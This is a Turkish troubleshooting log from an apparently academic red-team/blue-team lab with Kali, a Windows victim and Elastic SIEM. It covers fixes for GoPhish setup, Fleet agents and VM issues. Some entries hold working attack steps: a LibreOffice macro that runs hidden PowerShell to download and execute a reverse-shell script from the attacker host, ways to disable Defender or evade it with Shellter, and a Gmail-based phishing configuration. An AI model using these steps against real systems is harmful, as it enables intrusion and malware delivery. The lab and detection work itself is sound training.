# Sorun Giderme Günlüğü (Troubleshooting)

Karşılaşılan her hata + **nasıl çözdüğümüz** buraya. Rapor ve sunumda "şu sorunu şöyle çözdüm"
demek puan/güven kazandırır. Format:

```
### #<id> — <kısa başlık>   [faz]
**Belirti:** ne oldu / hata mesajı
**Neden:** kök sebep
**Çözüm:** adımlar / komut
**Durum:** ✅ çözüldü / ⏳ açık
```

---

## Bilinen tuzaklar (rehberden — proaktif, henüz yaşanmadı)

Bunlar rehberde/Discord'da geçmişte yaşanmış; muhtemelen bizde de çıkar. Çıkınca yukarı taşıyıp
"yaşandı" olarak işaretleyeceğiz.

### #K1 — Saldırgan Kali IP çakışması (.152)   [Faz 1]
**Belirti:** Sade Kali fabrika ayarında 192.168.4.152 ile gelir → Elastic makinesiyle çakışır.
**Neden:** İki VM aynı statik/DHCP IP'de.
**Çözüm:** Saldırgan Kali'de IP'yi 192.168.4.155'e çek (bkz. `docs/01-lab-setup.md` → D bölümü).
Ağ yöneticisinden veya `nmcli` / `ip addr` ile.
**Durum:** ⏳ Faz 1'de ele alınacak.

### #K2 — GoPhish apt kurulumunda repo/keyring hatası   [Faz 1]  ✅ YAŞANDI (2026-07-16)
**Belirti:** `sudo apt-get update` →
`NO_PUBKEY ED65462EC8D5E4C5` + `GPG error: kali-rolling InRelease`. Ardından `apt install gophish`
eski sürümü çekmeye çalıştı → `404 Not Found ... gophish_0.12.1-0kali3+b1_amd64.deb`.
**Neden:** Kali archive imza anahtarı (keyring) eskimiş → index güncellenmiyor → apt eski/silinmiş
paket sürümünü istiyor (404 aslında keyring sorununun türevi).
**Çözüm (uygulandı, işe yaradı):**
```bash
sudo wget https://archive.kali.org/archive-keyring.gpg -O /usr/share/keyrings/kali-archive-keyring.gpg
sudo apt-get update          # artık NO_PUBKEY yok; taze index (gophish 0.12.1-0kali5)
sudo apt-get install -y gophish
```
Sonuç: `gophish 0.12.1-0kali5` kuruldu (`/usr/bin/gophish`, config `/etc/gophish/config.json`).
**Durum:** ✅ Çözüldü.

### #K3 — Windows ping'e cevap vermiyor   [Faz 1]
**Belirti:** Kali'den `ping 192.168.4.153` cevapsız.
**Neden:** Windows Firewall ICMP echo'yu blokluyor.
**Çözüm:** Lab testi için ICMP'ye izin ver (yönetici PowerShell):
`New-NetFirewallRule -DisplayName "Allow ICMPv4-In" -Protocol ICMPv4 -IcmpType 8 -Direction Inbound -Action Allow`
Test bitince saldırı senaryosuna göre Firewall/Defender durumunu ayarla.
**Durum:** ⏳ Faz 1.

### #K4 — Ham msfvenom payload Defender'a yakalanıyor   [Faz 2]
**Belirti:** `reverse.exe` indirilir indirilmez Defender siler.
**Neden:** Bilinen imza.
**Çözüm:** (a) Önce obfuscated PowerShell reverse shell ile bağlan, `Set-MpPreference
-DisableRealtimeMonitoring $true` yap, sonra reverse.exe indir; VEYA (b) Shellter ile meşru bir
PE'ye enjekte et (T1027/T1036). Detay: `docs/02-red-team.md` §5.2/5.5.
**Durum:** ⏳ Faz 2.

### #K5 — GoPhish paneline tarayıcıdan erişilemiyor   [Faz 1]
**Belirti:** `https://<kali-ip>:3333` açılmıyor.
**Neden:** `admin_server.listen_url` 127.0.0.1'e bağlı.
**Çözüm:** `/etc/gophish/config.json` içinde `listen_url`'ü `0.0.0.0:3333` yap, GoPhish'i yeniden başlat.
**Durum:** ⏳ Faz 1.

### #K6 — Kibana Discover'da Windows logu düşmüyor   [Faz 1]
**Belirti:** `logs-*` boş / Windows olayları gelmiyor.
**Neden:** Elastic Agent enroll değil ya da servis kapalı.
**Çözüm:** Windows'ta `elastic-agent status` → healthy mi; Fleet > Agents'ta enrolled mı;
SIEM'de `systemctl status elasticsearch kibana`. Ajan yoksa Fleet'ten kurulum komutunu al
(bkz. `docs/01-lab-setup.md` → C bölümü).
**Durum:** ⏳ Faz 1.

---

## Yaşanan hatalar (kronolojik)

### #L1 — GoPhish keyring/404 (Faz 1)  ✅
Yukarıdaki **#K2**'nin gerçekleşmiş hâli — detay orada. Keyring yenileme çözdü.

### #L2 — Kurbanda Office/Excel YOK   [Faz 1 → Faz 2 blokeri]  ⛔ AÇIK KARAR
**Belirti:** Kurban VM'de (192.168.4.153) Excel/Word/Office bulunamadı.
- `HKLM\SOFTWARE\Microsoft\Office` boş; App Paths yok; dosya sisteminde EXCEL/WINWORD yok;
  LibreOffice yok. Sadece **OneNote (Store)** + Office Hub stub var.
**Neden:** Rehber "Office 2016 kurulu" varsayıyordu ama bu VM'de kurulu değil.
**Etki:** Klasik `.xlsm` makro ile initial access (T1566.001) ve ana Kibana kuralı
(`EXCEL.EXE → explorer.exe`) bu hâliyle çalışmaz.
**Seçenekler:** (A) MS Office kur, (B) `.hta`/`.lnk` pivot, (C) LibreOffice.
**KARAR (kullanıcı):** (C) **LibreOffice** kuruldu (26.2.4). Vektör = `.ods` makro; PowerShell parent
= `soffice.bin`. Tüm detection artifact'ları buna uyarlandı (bkz. `artifacts/red/macro/libreoffice-macro.md`
ve `docs/04`). Kuruluma dair notlar: **#L5** (winget fail → MSI), **#L6** (Tools drop).
**Durum:** ✅ Çözüldü (LibreOffice vektörü).

### #L3 — Defender Tamper Protection AÇIK   [Faz 2 notu]  ⚠️
**Belirti:** `Get-MpComputerStatus`: `RealTimeProtectionEnabled=True`, `IsTamperProtected=True`.
**Etki:** Rehberin 5.5 adımı `Set-MpPreference -DisableRealtimeMonitoring $true` **Tamper Protection
tarafından ENGELLENİR** (komut hata verir/etkisiz kalır).
**Çözüm/plan:** (a) AV evasion'ı **obfuscation** (T1027) ile göster (Defender'ı kapatmaya çalışmadan),
VEYA (b) Tamper Protection'ı GUI'den kapat (Windows Security > Virus & threat protection settings),
sonra disable komutunu göster. Aslında bu **iyi bir savunma hikayesi**: "Tamper Protection disable
tekniğini durdurdu" → raporda önlem olarak vurgula.
**Durum:** ⚠️ Faz 2 / Faz 5'te ele alınacak.

### #L5 — winget headless kurulum başarısız   [Faz 1]  ✅ (workaround)
**Belirti:** vmrun ile `winget install ... LibreOffice` → exit `0x8A15000F`, kurulum olmadı.
**Neden:** winget interaktif olmayan (headless) oturumda kaynak/agreement sorunları yaşıyor.
**Çözüm:** winget yerine **resmi MSI'yi doğrudan indir + sessiz kur**:
`Invoke-WebRequest <libreoffice MSI url> -OutFile ...; msiexec /i ... /qn /norestart`.
En son sürüm URL'i documentfoundation stable listesinden alındı (26.2.4).
**Durum:** ✅ MSI ile kuruldu.

### #L6 — Kurulum sırasında "VMware Tools not running"   [Faz 1]  ✅
**Belirti:** Uzun MSI kurulumu sırasında vmrun `Error: VMware Tools are not running in the guest`,
`runProgramInGuest` exit -1.
**Neden:** LibreOffice kurulumu esnasında VMware Tools servisi bir an yeniden başladı → vmrun bağlantısı düştü.
**Çözüm:** Panik yok — `msiexec` guest içinde bağımsız devam etti. Tools geri gelince
`fileExistsInGuest ...soffice.exe` ile doğrulandı (var). Uzun guest işlemlerinde bu beklenebilir;
işlem bitiminde ayrı bir doğrulama komutu çalıştır.
**Durum:** ✅ Kurulum tamamlanmış.

### #L7 — Host restart/suspend sonrası Windows "açılmamış" (boş ekran)   [operasyonel]  ✅
**Belirti:** Host suspend edilip yeniden başlatılınca Windows VM açılmamış gibi görünüyor (siyah/boş pencere).
**Gerçek:** VM'ler suspend'den geri geldi ve **çalışıyor** — `vmrun list` 3 VM, Windows `getGuestIPAddress`
= .153, `test` oturumu Active. Kali .155 + GoPhish `active` (pid korunmuş). Sadece **VMware konsol ekranı uykuda**.
- `vmrun captureScreen` 69 byte (boş) döndü = display framebuffer uykuda/render edilmemiş (OS ayakta).
**Denenen (İŞE YARAMADI):** konsola tıkla+tuş; ekran uyku zamanlayıcısını kapat (`powercfg`);
`vmrun suspend` + `start gui` (resume). Konsol "vmware" logosu / siyah kaldı.
**ÇÖZÜM (işe yaradı):** guest'e **soğuk (tam) yeniden başlatma** → `vmrun runProgramInGuest ...
shutdown.exe /r /t 0 /f`. Boot sonrası konsol düzgün render etti (342 KB gerçek screenshot, masaüstü geldi).
- Yan etki: restart sırasında Windows **bekleyen güncellemeleri** kurdu ("Working on updates" ~%93,
  ~birkaç dk). Güncelleme bitince build 19045.6456, LibreOffice + Elastic Agent + Sysmon sağlam.
**Önleme:** (1) VM'leri suspend yerine tam kapat/açık bırak; sunum günü erken aç. (2) Kurbanda
**Windows Update'i duraklat** + Faz 2'de internet izolasyonu → hem tekrar güncelleme derdi olmaz hem
de "kurban internete çıkmasın" şartı sağlanır.
**Durum:** ✅ Çözüldü (soğuk reboot; veri/servis kaybı yok).

### #L8 — LibreOffice makro açılışta çalışıyor ama shell gelmiyor → `Shell()` bozuk, `WScript.Shell` çözdü   [Faz 2]  ✅
**Belirti:** `.ods` açılıp "Enable Macros" denince (veya IDE'de F5) reverse shell Kali `nc 4443`'e düşmüyordu.
**Adım adım izolasyon (bu sıra raporda çok değerli):**
1. Payload doğru mu? Makrodaki base64 çözüldü → `TCPClient('192.168.4.155',4443)` düz reverse shell. ✅
2. Payload+ağ+nc çalışıyor mu? Aynı payload'ı kurbanda **doğrudan** (`powershell -EncodedCommand`)
   çalıştırdım → `nc`'ye `PS>` düştü. ✅ Yani payload, ağ, dinleyici sağlam.
3. Defender mı? `Get-MpThreatDetection` + Defender Operational log → **tespit/blok YOK**. AMSI engellemiyor.
4. Olay bağlama mı? `content.xml`: `dom:load → Module1.OnOpen, location=document` → **doğru**. Makro dosyada.
5. Makro tetikleniyor mu? Makroya `MsgBox Environ("SystemRoot")` → **kutu çıktı, `C:\Windows`** → makro
   çalışıyor, Windows'tayız, powershell yolu doğru. (Not: bir başka AI "Kali'de/Linux'ta açıyorsun,
   `powershell.exe` yok" dedi — ama biz Windows kurbandayız, geçerli değildi.)
6. `Shell()` mı? İlk şüphe: `Shell()` 852 karakterlik base64 argümanını yutuyor. Kısa **download cradle**'a
   (`IEX(...DownloadString)`) çevirdim → **yine gelmedi**. Cradle'ı **doğrudan** (Start-Process) çalıştırdım
   → `shran.txt` oluştu + `4443 Established` → **cradle mükemmel çalışıyor.** Demek suçlu tek şey: LibreOffice
   Basic **`Shell()` bu Windows kurulumunda harici process başlatamıyor** (sessiz başarısız, Basic hatası yok).
**ÇÖZÜM:** Makroda `Shell()` yerine **`WScript.Shell.Run`** (Windows COM):
```basic
Dim oShell As Object
sCmd = "powershell.exe -w hidden -ep bypass -nop -c IEX(New-Object Net.WebClient).DownloadString('http://192.168.4.155:8000/sh.ps1')"
oShell = CreateObject("WScript.Shell")
oShell.Run sCmd, 0, False
```
→ Dosya açılışında makro `WScript.Shell` ile powershell'i başlattı, cradle sh.ps1'i çekip çalıştırdı,
reverse shell `nc 4443`'e bağlandı. **TAM ZİNCİR ÇALIŞIYOR.** ✅
**Ek ders:** Payload'ı makroya gömmek yerine **cradle (T1105)** kullanmak hem `Shell` limitini aşar hem
daha gerçekçi. Kali'de `sh.ps1` + `python3 -m http.server 8000` gerekli.
**Durum:** ✅ Çözüldü (WScript.Shell + cradle). Bkz. `artifacts/red/macro/libreoffice-macro.md`.

### #L9 — Elasticsearch OOM-kill (RAM yetersiz) → Kibana 503 + §8 verisi yok   [Faz 4 / §8]  ⏳→✅
**Belirti:** Kibana `503`; ES `:9200` connection refused. Elastic VM'de
`systemctl status elasticsearch` = **`failed (Result: oom-kill)`** (exit 137, sabah 04:35'ten beri).
Bugünkü Windows index'leri (`sysmon_operational`, `powershell_operational`, `system.security`) **0 kayıt**;
`soffice→powershell` count=0.
**Neden:** Elastic VM'e **4GB** RAM ayrılmıştı; ES + Kibana + Fleet + metricbeat + OS bu RAM'e sığmadı →
ES **OOM killer** tarafından öldürüldü. ES saldırı boyunca ölü olduğundan Elastic Agent telemetrisi
ingest edilemedi (agent buffer'ı ~14 saatte düştü) → **§8 için hunt edilecek veri yok.**
**Çözüm:**
1. ES heap sınırla: `/etc/elasticsearch/jvm.options.d/heap.options` → `-Xms1g\n-Xmx1g`. (Tek başına yetmedi;
   cluster RED, boş RAM 47MB.)
2. **Elastic VM RAM'ini artır — asıl çözüm:** VM'i **TAM KAPAT** (⚠️ suspend'de RAM değişmez! resume→power off gerekir)
   → `.vmx` içinde `memsize "4096" → "6144"` → aç. (Host 15.8GB; 6+2+2=10GB rahat sığdı.)
3. Saldırıyı ES **açıkken tekrar tetikle** (`.ods` aç → macro → shell ...) → telemetri **canlı** Elastic'e
   aksın → sonra §8 KQL hunting + Security Rule.
**Ders (rapor/sunum):** SIEM under-provisioning + Elastic Agent buffer limitleri → merkezi tespitin
çalışması için SIEM'in sağlıklı/kaynaklı olması şart.
**Durum:** ✅ RAM 6GB'a çıkarıldı; ES açılışı + veri yeniden üretimi sürüyor.

### #L10 — Kurbanın Elastic Agent'ı ES'e hiç veri göndermiyor → re-enroll   [Faz 4 / §8]  ✅
**Belirti:** ES 6GB ile ayakta (yellow) ama Kibana'da kurban verisi yok. ES'te sadece Elastic VM'in
(`kali-purple-mciber`) kendi verisi + eski örnek (`desktop-ppihkhg`, 2024). `desktop-marie3n` = 0 kayıt.
Agent status: `fleet: FAILED (checkin to :8220 timeout)`. Fleet agents listesinde kurban **yok**.
**Neden:** ES/Fleet Server uzun süre ölüydü; kurbanın agent'ı **orphan enrollment** durumuna düşmüş
(Fleet onu tanımıyor, config eski). Bağlantı düzelse bile yeniden tanınmıyor.
**Çözüm:**
1. Fleet Server (`:8220`) + Kibana (`:5601`) ayağa geldi mi doğrula. **Not:** Kibana `localhost`'ta değil
   `192.168.4.152:5601`'de dinliyor (API çağrılarında bu IP'yi kullan).
2. Fleet enrollment token'ı al (Kibana API: `/api/fleet/enrollment_api_keys`) — kurbanın policy'si
   **"Windows Policy"** (`windows` + `system` entegrasyonları var).
3. Kurbanda **re-enroll:**
   `elastic-agent enroll --url=https://192.168.4.152:8220 --enrollment-token=<TOKEN> --insecure --force`
4. Sonuç: kurban Fleet'te **online**, backlog dahil telemetri ES'e aktı → `soffice→powershell=17`,
   C2=1, ScheduledTask=7. §8 hunting çalıştı.
**Ders:** SIEM/Fleet kesintisi agent'ı orphan bırakabilir; re-enroll temiz çözüm. Kibana IP-bind detayı.
**Durum:** ✅ Çözüldü — kurban telemetrisi Elastic'te.

### #L4 — vmrun guest exec tuzakları   [tüm fazlar / otomasyon notu]  ✅
**Belirti:** `runProgramInGuest` ile inline karmaşık komutlar exit 2/1 veriyor, çıktı dosyası oluşmuyor.
**Neden/çözüm:**
- Karmaşık shell komutunu **inline geçme**; script dosyasını guest'e kopyala, öyle çalıştır
  (Kali: `.sh` + `bash`; Windows: `.ps1`'i bir `.bat` içinden `powershell -File` ile çağır).
- PowerShell'de `if {} else {} | Out-File` = parse hatası ("empty pipe element"); önce değişkene ata,
  sonra yaz.
- `test` kullanıcısı `C:\Windows\Temp`'e yazamadı → çıktıyı `C:\Users\test\` altına al.
- `test` kullanıcısı **local admin ve High integrity** çalışıyor → vmrun ile elevated komut mümkün.
**Durum:** ✅ Kalıp oturdu (bkz. `scripts/` ileride).

### #L8 — Saldırgan Kali'de `nc` (netcat) yok   [Faz 2]  ✅
**Belirti:** `nc -lvnp 4443` → `nc: command not found`. Kontrol: nc/ncat/netcat/socat hiçbiri kurulu değil
(sade Kali imajı; nmap var ama ncat binary yok).
**Çözüm:** `sudo apt-get install -y netcat-traditional socat` → `nc` (`/usr/bin/nc`, v1.10) + socat geldi.
Artık `nc -lvnp 4443` çalışıyor. (netcat-traditional `-e` seçeneğini de verir → persistence bind-shell için lazım.)
**Durum:** ✅ Kuruldu.

### #L11 — GoPhish Gmail Sending Profile: `555 5.5.2 Syntax error, cannot decode response`   [Faz 2 / Delivery]  ✅
**Belirti:** Sending Profile (Gmail SMTP) → *Send Test Email* → Gmail (`gsmtp`) `555 5.5.2 Syntax error,
cannot decode response` döndürüyor. Hata `gsmtp`'den geldiği için bağlantı sağlam (Kali→Gmail OK); sorun
kimlik/komut çözümlemesinde.
**Denenen:** Port `465`→`587` (STARTTLS) tek başına çözmedi.
**Kök neden + çözüm (birlikte):**
- **App Password** kullanılmalı (normal Gmail şifresi değil; 2FA açık olmalı) ve GoPhish'e **boşluksuz**
  (16 karakter bitişik) yapıştırılmalı — Google `abcd efgh ijkl mnop` diye boşluklu gösterir, boşluklar
  AUTH base64'ünü bozup "cannot decode response" ürettiriyordu.
- **Host** = `smtp.gmail.com:587`, **Ignore Certificate Errors** ✅.
- **SMTP From** düz adres (`balci42tr@gmail.com`) — display-name'siz sadeleştirildi.
- Sonuç: *Send Test Email* → "Email Sent Successfully", test maili gelen kutusuna düştü ✅.
**Rapor notu:** Delivery (§3.3) — GoPhish kendi Gmail'imizle gerçek SMTP relay üzerinden gönderim yapacak
şekilde yapılandırıldı (hocanın yöntemi). MITRE T1566.002 (Spearphishing Link).
**Durum:** ✅ Çözüldü.
